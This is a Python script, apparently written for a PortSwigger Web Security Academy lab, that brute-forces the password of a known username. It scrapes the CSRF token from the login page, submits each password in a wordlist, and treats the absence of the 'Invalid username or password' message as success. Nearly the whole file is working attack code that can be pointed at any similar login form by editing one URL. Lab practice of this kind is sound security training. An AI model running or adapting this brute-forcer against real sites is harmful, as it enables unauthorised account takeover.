#!/usr/bin/env python3
"""
Password brute-force for the known valid username (ap).

The valid password is the one whose login response no longer contains the
"Invalid username or password" error (the login succeeds and redirects to the
account page).

Setup: put passwords.txt (one password per line) in the same folder, then run:
    python enum_passwords.py
"""
import urllib.request, urllib.parse, urllib.error, http.cookiejar, re, ssl

BASE = "https://0a490017035d5534833905a00004000f.web-security-academy.net"  # update if the lab URL changed
USERNAME = "ap"
TIMEOUT = 15
ctx = ssl.create_default_context()


def attempt(password):
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx),
    )
    html = opener.open(BASE + "/login", timeout=TIMEOUT).read().decode("utf-8", "ignore")
    m = re.search(r'name=["\']?csrf["\']?\s+value=["\']([^"\']+)', html)
    data = {"username": USERNAME, "password": password}
    if m:
        data["csrf"] = m.group(1)
    body = urllib.parse.urlencode(data).encode()
    try:
        resp = opener.open(BASE + "/login", data=body, timeout=TIMEOUT)
        return resp.geturl(), resp.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.geturl(), e.read().decode("utf-8", "ignore")


def main():
    with open("passwords.txt", encoding="utf-8") as f:
        passwords = list(dict.fromkeys(p.strip() for p in f if p.strip()))

    for p in passwords:
        final_url, text = attempt(p)
        failed = "Invalid username or password" in text
        print(f"{p:25} failed={failed}")
        if not failed:
            print(f"\n>>> SUCCESS  username='{USERNAME}'  password='{p}'")
            print(f">>> landed on: {final_url}")
            return

    print("\nNo valid password found - replace passwords.txt with the lab's "
          "'Candidate passwords' list and re-run.")


if __name__ == "__main__":
    main()
